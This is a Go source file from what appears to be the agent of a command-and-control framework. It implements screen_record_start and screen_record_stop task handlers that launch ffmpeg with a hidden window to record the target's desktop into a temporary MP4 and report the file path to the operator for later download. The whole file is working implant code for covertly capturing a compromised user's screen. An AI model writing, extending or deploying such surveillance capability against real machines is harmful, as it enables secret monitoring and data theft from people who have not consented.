//go:build linux || windows || darwin
// +build linux windows darwin

package main

// Screen recording task handlers (owned by the optional "screen" module).
// A recording is one background ffmpeg process writing H.264 into a temporary
// MP4 on the target. The file stays there for an explicit download task; the
// task result only reports the path, byte size, duration and ffmpeg's exit
// state, so task-result bounds are never put at risk.

import (
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"time"
)

const (
	screenRecordDefaultFPS        = 15
	screenRecordDefaultMaxSeconds = 600
	screenRecordMaxFPS            = 30
	screenRecordMaxSeconds        = 3600
	screenRecordMaxDisplay        = 8
	screenRecordStopTimeout       = 8 * time.Second
	screenRecordKillTimeout       = 3 * time.Second
	screenRecordStderrCap         = 4096
)

type screenRecordOptions struct {
	FPS        int
	MaxSeconds int
	Format     string
}

// parseScreenRecordDisplay parses the optional "display=N" command field. It
// is stricter than parseDisplayArg: any other token is refused rather than
// silently ignored, so a typo cannot record the wrong monitor.
func parseScreenRecordDisplay(command string) (int, error) {
	trimmed := strings.TrimSpace(command)
	if trimmed == "" {
		return 0, nil
	}
	display := 0
	for _, tok := range strings.FieldsFunc(trimmed, func(r rune) bool {
		return r == ',' || r == ';' || r == ' '
	}) {
		kv := strings.SplitN(strings.TrimSpace(tok), "=", 2)
		if len(kv) != 2 || !strings.EqualFold(strings.TrimSpace(kv[0]), "display") {
			return 0, fmt.Errorf("screen_record_start: unsupported command field %q (want display=N)", tok)
		}
		n, err := strconv.Atoi(strings.TrimSpace(kv[1]))
		if err != nil || n < 0 || n > screenRecordMaxDisplay {
			return 0, fmt.Errorf("screen_record_start: display must be 0..%d", screenRecordMaxDisplay)
		}
		display = n
	}
	return display, nil
}

// parseScreenRecordOptions parses the optional comma-separated data field:
// fps=1..30, max_seconds=1..3600, fmt=mp4.
func parseScreenRecordOptions(data string) (screenRecordOptions, error) {
	opts := screenRecordOptions{
		FPS:        screenRecordDefaultFPS,
		MaxSeconds: screenRecordDefaultMaxSeconds,
		Format:     "mp4",
	}
	trimmed := strings.TrimSpace(data)
	if trimmed == "" {
		return opts, nil
	}
	for _, part := range strings.Split(trimmed, ",") {
		part = strings.TrimSpace(part)
		if part == "" {
			continue
		}
		kv := strings.SplitN(part, "=", 2)
		if len(kv) != 2 {
			return opts, fmt.Errorf("screen_record_start: option %q must be key=value", part)
		}
		key := strings.ToLower(strings.TrimSpace(kv[0]))
		val := strings.TrimSpace(kv[1])
		switch key {
		case "fps":
			n, err := strconv.Atoi(val)
			if err != nil || n < 1 || n > screenRecordMaxFPS {
				return opts, fmt.Errorf("screen_record_start: fps must be 1..%d", screenRecordMaxFPS)
			}
			opts.FPS = n
		case "max_seconds":
			n, err := strconv.Atoi(val)
			if err != nil || n < 1 || n > screenRecordMaxSeconds {
				return opts, fmt.Errorf("screen_record_start: max_seconds must be 1..%d", screenRecordMaxSeconds)
			}
			opts.MaxSeconds = n
		case "fmt":
			if !strings.EqualFold(val, "mp4") {
				return opts, fmt.Errorf("screen_record_start: fmt must be mp4")
			}
			opts.Format = "mp4"
		default:
			return opts, fmt.Errorf("screen_record_start: unknown option %q (want fps, max_seconds, fmt)", key)
		}
	}
	return opts, nil
}

// buildScreenRecordFFmpegArgs constructs the ffmpeg invocation for one
// recording. rect/ok is the capture region resolved by the caller (only
// consulted when display > 0 on Windows/Linux). linuxDisplay is the X11
// DISPLAY string (ignored on other platforms).
func buildScreenRecordFFmpegArgs(goos string, rect screenRect, ok bool, display int, fps int, maxSeconds int, linuxDisplay, output string) ([]string, error) {
	if fps < 1 || fps > screenRecordMaxFPS {
		return nil, fmt.Errorf("invalid fps")
	}
	if maxSeconds < 1 || maxSeconds > screenRecordMaxSeconds {
		return nil, fmt.Errorf("invalid max_seconds")
	}
	if strings.TrimSpace(output) == "" {
		return nil, fmt.Errorf("missing output path")
	}
	args := []string{"-hide_banner", "-loglevel", "error", "-nostats"}
	switch goos {
	case "windows":
		args = append(args, "-f", "gdigrab", "-framerate", strconv.Itoa(fps), "-draw_mouse", "1")
		if display > 0 && ok {
			args = append(args,
				"-offset_x", strconv.Itoa(rect.X),
				"-offset_y", strconv.Itoa(rect.Y),
				"-video_size", fmt.Sprintf("%dx%d", rect.Width, rect.Height))
		}
		args = append(args, "-i", "desktop")
	case "linux":
		disp := strings.TrimSpace(linuxDisplay)
		if disp == "" {
			disp = ":0.0"
		}
		if !ok || rect.Width <= 0 || rect.Height <= 0 {
			return nil, fmt.Errorf("cannot resolve the display geometry")
		}
		size := fmt.Sprintf("%dx%d", rect.Width, rect.Height)
		offset := "+0,0"
		if display > 0 {
			offset = fmt.Sprintf("+%d,%d", rect.X, rect.Y)
		}
		args = append(args, "-f", "x11grab", "-framerate", strconv.Itoa(fps),
			"-draw_mouse", "1", "-video_size", size, "-i", disp+offset)
	case "darwin":
		if display > 0 {
			return nil, fmt.Errorf("screen_record_start: monitor selection (display=N) is not supported on macOS")
		}
		args = append(args, "-f", "avfoundation", "-framerate", strconv.Itoa(fps),
			"-capture_cursor", "1", "-i", "1:none")
	default:
		return nil, fmt.Errorf("screen_record_start: unsupported platform %s", goos)
	}
	args = append(args, "-an", "-c:v", "libx264", "-preset", "veryfast", "-pix_fmt", "yuv420p",
		"-t", strconv.Itoa(maxSeconds), "-y", output)
	return args, nil
}

// screenRecordLog is a bounded stderr sink for one ffmpeg process. ffmpeg can
// be chatty on failure; keeping only the first few KiB means a crashing
// encoder can never grow agent memory without bound.
type screenRecordLog struct {
	mu    sync.Mutex
	buf   []byte
	limit int
}

func (l *screenRecordLog) Write(p []byte) (int, error) {
	l.mu.Lock()
	defer l.mu.Unlock()
	remaining := l.limit - len(l.buf)
	if remaining > 0 {
		if len(p) > remaining {
			l.buf = append(l.buf, p[:remaining]...)
		} else {
			l.buf = append(l.buf, p...)
		}
	}
	return len(p), nil
}

func (l *screenRecordLog) String() string {
	l.mu.Lock()
	defer l.mu.Unlock()
	return strings.TrimSpace(string(l.buf))
}

type screenRecording struct {
	id         string
	path       string
	cmd        *exec.Cmd
	stdin      io.WriteCloser
	started    time.Time
	fps        int
	maxSeconds int
	done       chan struct{}
	ended      bool
	endedAt    time.Time
	exitErr    string
	log        *screenRecordLog
}

var (
	screenRecordMu     sync.Mutex
	screenRecordActive *screenRecording
)

func newScreenRecordID() string {
	var b [8]byte
	if _, err := rand.Read(b[:]); err != nil {
		return fmt.Sprintf("rec-%d", time.Now().UnixNano())
	}
	return "rec-" + hex.EncodeToString(b[:])
}

// findScreenRecordFFmpeg mirrors the WebRTC binary lookup without depending on
// the optional webrtc module (the screen module cannot reference a symbol that
// is dropped when webrtc is excluded).
func findScreenRecordFFmpeg() string {
	if p := strings.TrimSpace(os.Getenv("FORGEC2_FFMPEG")); p != "" {
		if st, err := os.Stat(p); err == nil && !st.IsDir() {
			return p
		}
	}
	if p, err := exec.LookPath("ffmpeg"); err == nil {
		return p
	}
	if runtime.GOOS == "windows" {
		if p, err := exec.LookPath("ffmpeg.exe"); err == nil {
			return p
		}
		if exe, err := os.Executable(); err == nil {
			p := filepath.Join(filepath.Dir(exe), "ffmpeg.exe")
			if st, err := os.Stat(p); err == nil && !st.IsDir() {
				return p
			}
		}
	}
	return ""
}

func handleScreenRecordStart(task Task, res *TaskResult) {
	display, err := parseScreenRecordDisplay(task.Command)
	if err != nil {
		res.Error = err.Error()
		return
	}
	opts, err := parseScreenRecordOptions(task.Data)
	if err != nil {
		res.Error = err.Error()
		return
	}
	ffmpeg := findScreenRecordFFmpeg()
	if ffmpeg == "" {
		res.Error = "screen_record_start: ffmpeg not found on PATH (install ffmpeg or set FORGEC2_FFMPEG to its full path)"
		return
	}
	rect, ok := resolveCaptureRect(display)
	if display > 0 && !ok {
		res.Error = fmt.Sprintf("screen_record_start: display %d is not available", display)
		return
	}
	tmp, err := os.CreateTemp("", "fc2-rec-*.mp4")
	if err != nil {
		res.Error = "screen_record_start: temp file: " + err.Error()
		return
	}
	outPath := tmp.Name()
	_ = tmp.Close()

	args, err := buildScreenRecordFFmpegArgs(runtime.GOOS, rect, ok, display, opts.FPS, opts.MaxSeconds, os.Getenv("DISPLAY"), outPath)
	if err != nil {
		_ = os.Remove(outPath)
		res.Error = err.Error()
		return
	}
	cmd := exec.Command(ffmpeg, args...)
	applyHideWindow(cmd)
	log := &screenRecordLog{limit: screenRecordStderrCap}
	cmd.Stderr = log
	stdin, err := cmd.StdinPipe()
	if err != nil {
		_ = os.Remove(outPath)
		res.Error = "screen_record_start: stdin pipe: " + err.Error()
		return
	}

	rec := &screenRecording{
		id:         newScreenRecordID(),
		path:       outPath,
		cmd:        cmd,
		stdin:      stdin,
		started:    time.Now(),
		fps:        opts.FPS,
		maxSeconds: opts.MaxSeconds,
		done:       make(chan struct{}),
		log:        log,
	}

	screenRecordMu.Lock()
	if active := screenRecordActive; active != nil {
		state := "running"
		if active.ended {
			state = "ended; call screen_record_stop to collect it"
		}
		id := active.id
		screenRecordMu.Unlock()
		_ = os.Remove(outPath)
		res.Error = fmt.Sprintf("screen_record_start: a recording is already active (id=%s, %s)", id, state)
		return
	}
	if err := cmd.Start(); err != nil {
		screenRecordMu.Unlock()
		_ = os.Remove(outPath)
		res.Error = fmt.Sprintf("screen_record_start: ffmpeg start: %v", err)
		return
	}
	screenRecordActive = rec
	screenRecordMu.Unlock()

	go screenRecordWait(rec)
	res.Output = fmt.Sprintf("recording started: id=%s\nfps=%d max_seconds=%d\npath=%s", rec.id, rec.fps, rec.maxSeconds, rec.path)
}

func screenRecordWait(rec *screenRecording) {
	err := rec.cmd.Wait()
	msg := ""
	if err != nil {
		msg = err.Error()
		if detail := rec.log.String(); detail != "" {
			if len(detail) > 400 {
				detail = detail[:400]
			}
			msg += ": " + detail
		}
	}
	screenRecordMu.Lock()
	rec.ended = true
	rec.endedAt = time.Now()
	rec.exitErr = msg
	close(rec.done)
	screenRecordMu.Unlock()
}

func handleScreenRecordStop(task Task, res *TaskResult) {
	_ = task
	screenRecordMu.Lock()
	rec := screenRecordActive
	if rec == nil {
		screenRecordMu.Unlock()
		res.Error = "screen_record_stop: no active recording"
		return
	}
	ended := rec.ended
	stdin := rec.stdin
	screenRecordMu.Unlock()

	if !ended {
		// "q" on stdin asks ffmpeg to flush the MP4 trailer and exit cleanly;
		// killing it first would leave an unplayable file.
		if stdin != nil {
			_, _ = io.WriteString(stdin, "q\n")
			_ = stdin.Close()
		}
		select {
		case <-rec.done:
		case <-time.After(screenRecordStopTimeout):
			screenRecordMu.Lock()
			stillRunning := !rec.ended
			screenRecordMu.Unlock()
			if stillRunning {
				if rec.cmd.Process != nil {
					_ = rec.cmd.Process.Kill()
				}
			}
			select {
			case <-rec.done:
			case <-time.After(screenRecordKillTimeout):
				res.Error = "screen_record_stop: ffmpeg did not exit after stop/kill (path=" + rec.path + ")"
				return
			}
		}
	}

	screenRecordMu.Lock()
	endedAt := rec.endedAt
	exitErr := rec.exitErr
	if screenRecordActive == rec {
		screenRecordActive = nil
	}
	screenRecordMu.Unlock()

	elapsed := endedAt.Sub(rec.started).Seconds()
	if elapsed < 0 {
		elapsed = 0
	}
	st, statErr := os.Stat(rec.path)
	if statErr != nil {
		if exitErr != "" {
			res.Error = fmt.Sprintf("screen_record_stop: recording failed (%s): %v", exitErr, statErr)
		} else {
			res.Error = fmt.Sprintf("screen_record_stop: recording file missing: %v", statErr)
		}
		return
	}
	if st.Size() == 0 {
		if exitErr != "" {
			res.Error = fmt.Sprintf("screen_record_stop: ffmpeg exited with no output (%s, path=%s)", exitErr, rec.path)
		} else {
			res.Error = fmt.Sprintf("screen_record_stop: recording is empty (path=%s)", rec.path)
		}
		return
	}
	out := fmt.Sprintf("recording stopped: id=%s\npath=%s\nbytes=%d\nduration=%.1fs", rec.id, rec.path, st.Size(), elapsed)
	if exitErr != "" {
		out += "\nwarning: ffmpeg exited with error: " + exitErr
	}
	res.Output = out
}
